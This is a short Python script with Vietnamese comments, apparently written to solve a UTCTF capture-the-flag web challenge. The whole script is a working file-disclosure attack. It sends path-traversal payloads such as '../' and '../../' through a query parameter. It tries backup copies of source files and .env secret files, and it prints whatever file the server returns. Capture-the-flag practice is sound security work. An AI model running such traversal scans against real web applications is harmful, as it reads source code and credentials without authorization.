import requests

url = "http://challenge.utctf.live:5888/getFlag"

# Các file backup mã nguồn tiềm năng
source_files = ["app.py", "server.py", "main.py", "api.py", "wsgi.py"]
extensions = [".bak", ".old", "~", ".save"]

payloads = []
for f in source_files:
    for ext in extensions:
        fname = f + ext
        payloads.append(fname)
        payloads.append("../" + fname)
        payloads.append("../../" + fname)

# Thử thêm các file cấu hình
payloads += [".env", "../.env", "../../.env", "requirements.txt", "../requirements.txt"]

print(f"{'Payload':<30} | {'Status'}")
print("-" * 45)

for p in payloads:
    try:
        r = requests.get(url, params={'f': p}, timeout=5)
        if r.status_code == 200:
            print(f"\033[92m{p:<30} | {r.status_code} - FOUND!\033[0m")
            print("\n--- NỘI DUNG FILE ---\n")
            print(r.text)
            print("\n---------------------\n")
            # Nếu tìm thấy file mã nguồn, dừng lại để phân tích logic
            break
        elif r.status_code == 202:
            print(f"{p:<30} | {r.status_code} - Bị chặn (đợi 5p)")
        else:
            # 404 thì bỏ qua cho gọn
            pass
    except:
        pass